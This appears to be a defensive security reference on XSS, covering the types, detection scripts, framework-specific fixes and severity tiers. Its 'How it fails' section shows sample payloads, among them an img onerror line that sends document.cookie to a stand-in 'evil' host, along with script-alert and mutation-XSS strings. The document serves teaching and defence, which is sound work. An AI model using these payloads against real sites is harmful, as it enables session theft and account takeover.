# XSS — Cross-Site Scripting

## What it is

XSS is when attacker-controlled data ends up running as code in another user's browser. Three flavors:

- **Reflected** — the payload is in the request (URL, form field, header) and the server echoes it into the response unencoded.
- **Stored** — the payload is persisted (DB, file) and rendered to other users later.
- **DOM-based** — the payload never touches the server; client JS reads it from `location.hash`, `document.referrer`, `postMessage`, etc. and writes it to a sink (`innerHTML`, `document.write`, `eval`).

The fix is never "filter the payload." The fix is **context-correct output encoding** at the sink, plus refusing to use string-to-HTML sinks at all.

## How it fails

- **Reflected, server-rendered**: `GET /search?q=<script>alert(1)</script>` → server returns `<p>Results for <script>alert(1)</script></p>`. One click on a phishing link runs JS as the victim.
- **Stored, comment field**: an attacker posts `<img src=x onerror=fetch('//evil/?c='+document.cookie)>` into a comments table; every subsequent page-view ships the session cookie offsite.
- **DOM-based, hash router**: `document.getElementById('out').innerHTML = location.hash.slice(1)` → URL `#<img src=x onerror=...>` executes on load, server logs see nothing.
- **Mutation XSS via `innerHTML`**: an attacker-supplied string is sanitized by a string-level filter, then assigned to `.innerHTML`, where the browser parses it and produces script-bearing nodes the filter never saw (`<noscript><p title="</noscript><img src=x onerror=...>">`).
- **Framework escape hatches**: `dangerouslySetInnerHTML={{ __html: comment.body }}`, `v-html="comment.body"`, Django `{{ body|safe }}`, Jinja `{% autoescape false %}` — any one turns a safe-by-default template into a stored-XSS sink.

## How to detect

- **Static (source review)**:
  - Run `node skill/scripts/ban-check.mjs <dir>` — the ban list flags `innerHTML`/`outerHTML` assignment (`no-innerhtml-assignment`), `document.write` (`no-document-write`), React `dangerouslySetInnerHTML` (`no-dangerously-set-inner-html`), Vue `v-html` (`no-vue-v-html`), Django `mark_safe()` (`no-django-mark-safe`), Jinja `autoescape=False` (`no-jinja-autoescape-off`).
  - Taint sweep: `node skill/scripts/taint-grep.mjs <dir>` — flags flows from `req.body|req.query|req.params|request.GET|request.POST` into `innerHTML|dangerouslySetInnerHTML|document.write|render`.
  - Grep escape-hatch helpers: `grep -RE "mark_safe|\\|safe|\\| ?raw|\\|n\\b" templates/`.
- **Live (probe)**:
  - Only after `node skill/scripts/probe-auth.mjs <url>` returns `authorized: true`.
  - Inspect inline-script context with a HEAD/GET:
    ```bash
    curl -s -H "User-Agent: supersecure-passive" "$URL" | grep -oE "Content-Security-Policy:.*" 
    ```
  - **Do not** inject test payloads (`<script>alert(1)</script>`) via this skill — that's active testing; route to Burp/ZAP.

## How to fix

Canonical pattern: pick the **right encoding for the right context** (HTML body, HTML attribute, JS string, CSS, URL component) and let the framework apply it. Never assemble HTML by concatenation. For rich-text inputs that legitimately need HTML, sanitize through an allowlist library (DOMPurify, bleach, sanitize-html) — never a hand-rolled regex.

### Input validation

Input validation is a **defense in depth** layer; it does not replace output encoding. Validate:
- **Type** — string? number? UUID? Use a schema validator (zod, pydantic, ActiveModel) at the boundary.
- **Length** — bound it. A 1MB "name" field is the problem.
- **Allowlist over denylist** — `^[a-zA-Z0-9_-]+$` for slugs is fine; "strip `<script>`" is not.
- **Reject, don't sanitize**, when the field is structured (email, URL, phone). Sanitizing-then-using muddies the trust boundary; rejecting is auditable.

### Output encoding

- HTML body context: HTML-encode (`&` `<` `>`). All major templates do this by default — keep autoescape on.
- HTML attribute context: HTML-encode and quote the attribute. Never put untrusted data into `style=`, `srcdoc=`, `href=` (for `javascript:` schemes), or event handlers.
- JS string context: use `JSON.stringify()` server-side, then drop the result into a `<script>` block. Never `<script>var x = "{{ user_input }}";</script>` with raw substitution.
- URL context: `encodeURIComponent` / `urllib.parse.quote` for path/query parts.
- CSS context: limit to allowlisted properties; never inline user values in `style=`.

### Stack snippets

**Express (with EJS / nunjucks autoescape on, plus DOMPurify for rich text)**:
```js
import createDOMPurify from 'isomorphic-dompurify';
const DOMPurify = createDOMPurify();
app.post('/comment', (req, res) => {
  const clean = DOMPurify.sanitize(req.body.body, { ALLOWED_TAGS: ['b','i','em','strong','a','p','br'], ALLOWED_ATTR: ['href'] });
  db.comments.insert({ body: clean, author: req.user.id });
  res.redirect('/post/' + encodeURIComponent(req.body.postId));
});
// Template (EJS): <%- comment.body %> ONLY because we sanitized; otherwise <%= comment.body %>.
```

**Next.js (App Router, React)**:
```tsx
// Default: React escapes children. Do not reach for dangerouslySetInnerHTML.
export default function Comment({ body }: { body: string }) {
  return <p>{body}</p>;
}
// Only for sanitized rich text:
import DOMPurify from 'isomorphic-dompurify';
export function RichComment({ html }: { html: string }) {
  const clean = DOMPurify.sanitize(html);
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

**Django**:
```python
# settings.py — DjangoTemplates autoescape is on by default. Leave it.
# views.py
from django.utils.html import escape  # rarely needed; template autoescape handles it
import bleach
def comment_create(request):
    body = bleach.clean(
        request.POST['body'],
        tags=['b','i','em','strong','a','p','br'],
        attributes={'a': ['href']},
        strip=True,
    )
    Comment.objects.create(body=body, author=request.user)
    return redirect('post-detail', pk=request.POST['post_id'])
# template: {{ comment.body|safe }} ONLY because we ran bleach; otherwise {{ comment.body }}.
```

**Flask**:
```python
import bleach
from markupsafe import escape
@app.post('/comment')
def comment():
    clean = bleach.clean(request.form['body'], tags=['b','i','em','a'], strip=True)
    db.session.add(Comment(body=clean, author_id=current_user.id))
    db.session.commit()
    return redirect(url_for('post', id=request.form['post_id']))
# Jinja autoescape is on for .html templates; keep it: {{ comment.body }}.
```

**FastAPI**:
```python
import bleach
from pydantic import BaseModel, constr
class CommentIn(BaseModel):
    body: constr(strip_whitespace=True, max_length=10_000)
    post_id: int
@app.post('/comment')
def create(c: CommentIn, user=Depends(current_user)):
    clean = bleach.clean(c.body, tags=['b','i','em','a'], strip=True)
    return repo.add(Comment(body=clean, post_id=c.post_id, author_id=user.id))
```

**Rails**:
```ruby
# ApplicationController already includes ActionView::Helpers::SanitizeHelper.
class CommentsController < ApplicationController
  def create
    clean = sanitize(params[:body], tags: %w[b i em strong a p br], attributes: %w[href])
    Comment.create!(body: clean, user: current_user, post_id: params[:post_id])
    redirect_to post_path(params[:post_id])
  end
end
# View: <%= comment.body.html_safe %> ONLY after sanitize; default <%= comment.body %>.
```

**Spring (Thymeleaf)**:
```java
// Thymeleaf th:text auto-escapes. Don't reach for th:utext on user input.
@PostMapping("/comment")
public String create(@Valid @RequestBody CommentRequest req, Principal p) {
    PolicyFactory policy = Sanitizers.FORMATTING.and(Sanitizers.LINKS);
    String clean = policy.sanitize(req.getBody());
    commentRepo.save(new Comment(clean, p.getName(), req.getPostId()));
    return "redirect:/post/" + req.getPostId();
}
```

**Static sites (Cloudflare Pages / Vercel / Netlify)**: pair output encoding with a strict CSP via headers config. See `reference/csp.md`.

## Severity criteria

Cite the [severity ladder](../../SECURITY.md#severity-ladder) by tier name.

- Stored XSS in any authenticated surface, or any XSS in admin pages → **P1** (account takeover via session cookie / CSRF chain).
- Stored XSS reachable pre-auth on a high-traffic surface (homepage, signup) → **P0**.
- Reflected XSS on a low-traffic surface, requires user click + auth → **P2**.
- DOM XSS in a feature only reachable after navigating through a deep authenticated flow → **P2**.
- CSP `unsafe-inline`/`unsafe-eval` with no current confirmed XSS → **P3** hardening gap (promotes to **P1** the moment a sink is found).

## References

- OWASP: [Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- OWASP: [DOM based XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html)
- CWE-79: [Improper Neutralization of Input During Web Page Generation](https://cwe.mitre.org/data/definitions/79.html)
- MDN: [Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy)
- DOMPurify: <https://github.com/cure53/DOMPurify>
